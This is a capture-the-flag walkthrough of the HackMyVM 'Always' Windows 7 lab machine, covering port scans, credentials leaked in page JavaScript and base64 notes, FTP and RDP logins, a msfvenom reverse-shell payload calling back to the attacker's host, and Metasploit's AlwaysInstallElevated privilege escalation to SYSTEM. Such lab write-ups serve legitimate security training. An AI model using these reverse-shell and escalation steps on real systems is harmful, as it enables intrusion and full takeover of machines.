---
date: 2025-01-25T10:17:45+08:00
title : 'HackMyVM-Always'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sT -sVC -O 192.168.1.40 -p 21,135,139,445,3389,5357,8080,49152,49153,49154,49155,49156,49157 -o nmapscan/nmap_tcp
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
| ftp-syst:
|_  SYST: Windows_NT
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds  Windows 7 Professional 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
3389/tcp  open  ms-wbt-server Microsoft Terminal Service
|_ssl-date: 2025-01-25T02:47:13+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=Always-PC
| Not valid before: 2024-10-02T08:06:05
|_Not valid after:  2025-04-03T08:06:05
5357/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Service Unavailable
8080/tcp  open  http          Apache httpd 2.4.57 ((Win64))
|_http-open-proxy: Proxy might be redirecting requests
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: We Are Sorry
|_http-server-header: Apache/2.4.57 (Win64)
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49156/tcp open  msrpc         Microsoft Windows RPC
49157/tcp open  msrpc         Microsoft Windows RPC
MAC Address: 08:00:27:FB:8F:B5 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|media device
Running (JUST GUESSING): Microsoft Windows 2008|7|Vista|8.1|10|2012 (98%), Microsoft embedded (95%)
OS CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1 cpe:/o:microsoft:windows_7 cpe:/o:microsoft:windows_vista cpe:/o:microsoft:windows_8.1 cpe:/o:microsoft:windows_10 cpe:/h:microsoft:xbox_one cpe:/o:microsoft:windows_server_2012:r2
Aggressive OS guesses: Microsoft Server 2008 R2 SP1 (98%), Microsoft Windows Vista SP2 or Windows 7 or Windows Server 2008 R2 or Windows 8.1 (98%), Microsoft Windows 7 or 8.1 R1 or Server 2008 R2 SP1 (98%), Microsoft Windows Server 2008 R2 SP1 or Windows 7 SP1 (97%), Microsoft Windows 7 or Windows Server 2008 R2 (97%), Microsoft Windows Server 2008 SP2 or Windows 10 or Xbox One (95%), Microsoft Windows 7 or Windows Server 2008 R2 or Windows 8.1 (95%), Microsoft Windows Server 2008 R2 (95%), Microsoft Windows 10 1507 - 1607 (95%), Microsoft Windows 10 1511 - 1607 (95%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: Host: ALWAYS-PC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery:
|   OS: Windows 7 Professional 7601 Service Pack 1 (Windows 7 Professional 6.1)
|   OS CPE: cpe:/o:microsoft:windows_7::sp1:professional
|   Computer name: Always-PC
|   NetBIOS computer name: ALWAYS-PC\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2025-01-25T04:47:08+02:00
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-time:
|   date: 2025-01-25T02:47:08
|_  start_date: 2025-01-25T02:28:01
| smb2-security-mode:
|   2:1:0:
|_    Message signing enabled but not required
|_clock-skew: mean: -30m00s, deviation: 1h00m00s, median: 0s
|_nbstat: NetBIOS name: ALWAYS-PC, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:fb:8f:b5 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ nmap -sU --top-ports 25 192.168.1.40 -o nmapscan/nmap_udp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-01-24 21:46 EST
Nmap scan report for 192.168.1.40
Host is up (0.00053s latency).

PORT      STATE         SERVICE
53/udp    closed        domain
67/udp    open|filtered dhcps
68/udp    open|filtered dhcpc
69/udp    open|filtered tftp
111/udp   closed        rpcbind
123/udp   closed        ntp
135/udp   open|filtered msrpc
137/udp   open          netbios-ns
138/udp   open|filtered netbios-dgm
139/udp   open|filtered netbios-ssn
161/udp   open|filtered snmp
162/udp   open|filtered snmptrap
445/udp   closed        microsoft-ds
500/udp   open|filtered isakmp
514/udp   closed        syslog
520/udp   open|filtered route
631/udp   closed        ipp
998/udp   closed        puparp
1434/udp  closed        ms-sql-m
1701/udp  open|filtered L2TP
1900/udp  closed        upnp
4500/udp  open|filtered nat-t-ike
5353/udp  open|filtered zeroconf
49152/udp open|filtered unknown
49154/udp closed        unknown
MAC Address: 08:00:27:FB:8F:B5 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.1.40:8080 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x txt,php,zip,html --random-agent
/index.html           (Status: 200) [Size: 178]
/admin                (Status: 301) [Size: 239] [--> http://192.168.1.40:8080/admin/]
/Index.html           (Status: 200) [Size: 178]
/INDEX.html           (Status: 200) [Size: 178]
/Admin                (Status: 301) [Size: 239] [--> http://192.168.1.40:8080/Admin/]

$ curl http://192.168.1.40:8080/admin/
...
<body>
    <div class="container">
        <h2>Login</h2>
        <form id="loginForm" action="admin_notes.html" method="POST" onsubmit="return validateForm()">
            <input type="text" id="username" name="username" placeholder="Username" required>
            <input type="password" id="password" name="password" placeholder="Password" required>
            <button type="submit">Login</button>
        </form>
        <div class="error" id="errorMessage"></div>
        <div class="footer">2024 Always Corp. All Rights Reserved.</div>
    </div>

    <script>
        function validateForm() {
            const username = document.getElementById("username").value;
            const password = document.getElementById("password").value;
            const errorMessage = document.getElementById("errorMessage");


            if (username === "admin" && password === "adminpass123") {
                return true;
            }

            errorMessage.textContent = "Invalid Username Or Password!";
            return false;
        }
    </script>
</body>
</html>


$ echo "ZnRwdXNlcjpLZWVwR29pbmdCcm8hISE=" | base64 -d
ftpuser:KeepGoingBro!!!

$ ftp 192.168.1.40
Connected to 192.168.1.40.
220 Microsoft FTP Service
Name (192.168.1.40:dingtom): ftpuser
331 Password required for ftpuser.
Password:
230 User logged in.
Remote system type is Windows_NT.
ftp> dir
229 Entering Extended Passive Mode (|||49159|)
150 Opening ASCII mode data connection.
10-01-24  07:17PM                   56 robots.txt
226 Transfer complete.
ftp> get robots.txt
local: robots.txt remote: robots.txt
229 Entering Extended Passive Mode (|||49161|)
150 Opening ASCII mode data connection.
100% |***************************************************|    56       63.73 KiB/s    00:00 ETA
226 Transfer complete.
56 bytes received in 00:00 (27.43 KiB/s)
ftp> bye
221 Goodbye.


[21:52:39] dingtom@192.168.1.32:~ $ cat robots.txt
User-agent: *
Disallow: /admins-secret-pagexxx.html


$ curl http://192.168.1.40:8080/
<DOCTYPE html>
<head>
        <title>We Are Sorry</title>
</head>
<body>
        <center><h1>Our Site Is Under Maintenance. Please Come Back Again Later.</h1></center>
</body>
</html>

$ cat robots.txt
User-agent: *
Disallow: /admins-secret-pagexxx.html

$ curl http://192.168.1.40:8080/admins-secret-pagexxx.html
...
</head>
<body>
    <div class="container">
        <h2>Admin's Secret Notes</h2>
        <ul>
            <li>1) Disable the firewall and Windows Defender.</li>
            <li>2) Enable FTP and SSH.</li>
            <li>3) Start the Apache server.</li>
            <li>4) Don't forget to change the password for user 'always'. Current password is "WW91Q2FudEZpbmRNZS4hLiE=".</li>
        </ul>
    </div>
</body>
</html>

$ echo "WW91Q2FudEZpbmRNZS4hLiE=" | base64 -d
YouCantFindMe.!.!
```

使用 RDP 登录

使用凭据

```text
ftpuser:KeepGoingBro!!!
```

![截图 1](assets/001.png)

要通过远程桌面服务 (Terminal Hizmetleri) 访问这台远程计算机，您需要拥有登录的权限。默认情况下，Remote Desktop Users 组的成员拥有该权限。如果您不是 Remote Desktop Users 组的成员，或者所在的组没有相关权限，您需要获取该权限才能进行远程访问

那我们直接在靶机里面登录

登录成功

![截图 2](assets/002.png)

```text
$ msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.1.32 LPORT=1234 -f exe > shell.exe
```

在靶机上使用 IE 浏览器下载下来并且运行

```text
$ msfconsole
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_https
msf6 exploit(multi/handler) > set lhost 192.168.1.32
msf6 exploit(multi/handler) > set lport 1234
msf6 exploit(multi/handler) > exploit

[*] Started HTTPS reverse handler on https://192.168.1.32:1234
[!] https://192.168.1.32:1234 handling request from 192.168.1.40; (UUID: b8g1tx2r) Without a database connected that payload UUID tracking will not work!
[*] https://192.168.1.32:1234 handling request from 192.168.1.40; (UUID: b8g1tx2r) Staging x64 payload (204892 bytes) ...
[!] https://192.168.1.32:1234 handling request from 192.168.1.40; (UUID: b8g1tx2r) Without a database connected that payload UUID tracking will not work!
[*] Meterpreter session 1 opened (192.168.1.32:1234 -> 192.168.1.40:49195) at 2025-01-24 23:13:12 -0500

meterpreter >
meterpreter > bg
[*] Backgrounding session 1...
msf6 exploit(multi/handler) > use multi/recon/local_exploit_suggester
msf6 post(multi/recon/local_exploit_suggester) > show options

Module options (post/multi/recon/local_exploit_suggester):

   Name             Current Setting  Required  Description
   ----             ---------------  --------  -----------
   SESSION                           yes       The session to run this module on
   SHOWDESCRIPTION  false            yes       Displays a detailed description for the available exploits


View the full module info with the info, or info -d command.

msf6 post(multi/recon/local_exploit_suggester) > set session 1
session => 1
msf6 post(multi/recon/local_exploit_suggester) > sessions

Active sessions
===============

  Id  Name  Type                     Information                    Connection
  --  ----  ----                     -----------                    ----------
  1         meterpreter x64/windows  Always-PC\ftpuser @ ALWAYS-PC  192.168.1.32:1234 -> 192.168.1.40:49195 (192.168.1.40
                                                                    )

msf6 post(multi/recon/local_exploit_suggester) > exploit

[*] 192.168.1.40 - Collecting local exploits for x64/windows...
[*] 192.168.1.40 - 198 exploit checks are being tried...
...
[*] Running check method for exploit 47 / 47
[*] 192.168.1.40 - Valid modules for session 1:
============================

 #   Name                                                           Potentially Vulnerable?  Check Result
 -   ----                                                           -----------------------  ------------
 1   exploit/windows/local/always_install_elevated                  Yes                      The target is vulnerable.
 2   exploit/windows/local/bypassuac_comhijack                      Yes                      The target appears to be vulnerable.
 3   exploit/windows/local/bypassuac_eventvwr                       Yes                      The target appears to be vulnerable.
 4   exploit/windows/local/cve_2019_1458_wizardopium                Yes                      The target appears to be vulnerable.
 5   exploit/windows/local/cve_2020_0787_bits_arbitrary_file_move   Yes                      The service is running, but could not be validated. Vulnerable Windows 7/Windows Server 2008 R2 build detected!
 6   exploit/windows/local/cve_2020_1054_drawiconex_lpe             Yes                      The target appears to be vulnerable.
 7   exploit/windows/local/cve_2021_40449                           Yes                      The service is running, but could not be validated. Windows 7/Windows Server 2008 R2 build detected!
 8   exploit/windows/local/ms10_092_schelevator                     Yes                      The service is running, but could not be validated.
 9   exploit/windows/local/ms14_058_track_popup_menu                Yes                      The target appears to be vulnerable.
 10  exploit/windows/local/ms15_051_client_copy_image               Yes                      The target appears to be vulnerable.
 11  exploit/windows/local/ms15_078_atmfd_bof                       Yes                      The service is running, but could not be validated.
 12  exploit/windows/local/ms16_014_wmi_recv_notif                  Yes                      The target appears to be vulnerable.
 13  exploit/windows/local/tokenmagic                               Yes                      The target appears to be vulnerable.
 14  exploit/windows/local/virtual_box_opengl_escape                Yes                      The service is running, but could not be validated.
 15  exploit/windows/local/agnitum_outpost_acs                      No                       The target is not exploitable.
 16  exploit/windows/local/bits_ntlm_token_impersonation            No                       The target is not exploitable.
 17  exploit/windows/local/bypassuac_dotnet_profiler                No                       The target is not exploitable.
...
[*] Post module execution completed

msf6 post(multi/recon/local_exploit_suggester) > use exploit/windows/local/always_install_elevated
msf6 exploit(windows/local/always_install_elevated) > set session 1
session => 1
msf6 exploit(windows/local/always_install_elevated) > exploit

[*] Started reverse TCP handler on 192.168.1.32:4444
[*] Uploading the MSI to C:\Users\ftpuser\AppData\Local\Temp\zqvYqjKivP.msi ...
[*] Executing MSI...
[*] Sending stage (177734 bytes) to 192.168.1.40
[+] Deleted C:\Users\ftpuser\AppData\Local\Temp\zqvYqjKivP.msi
[*] Meterpreter session 2 opened (192.168.1.32:4444 -> 192.168.1.40:49199) at 2025-01-24 23:19:06 -0500

meterpreter > shell
Process 2148 created.
Channel 2 created.
Microsoft Windows [S r m 6.1.7601]
Telif Hakk  (c) 2009 Microsoft Corporation. T m haklar  sakl d r.

C:\Windows\system32>whoami
nt authority\system

c:\Users\Always\Desktop>type user.txt
HMV{You_Found_Me!}
c:\Users\Administrator\Desktop>type root.txt
HMV{White_Flag_Raised}
```
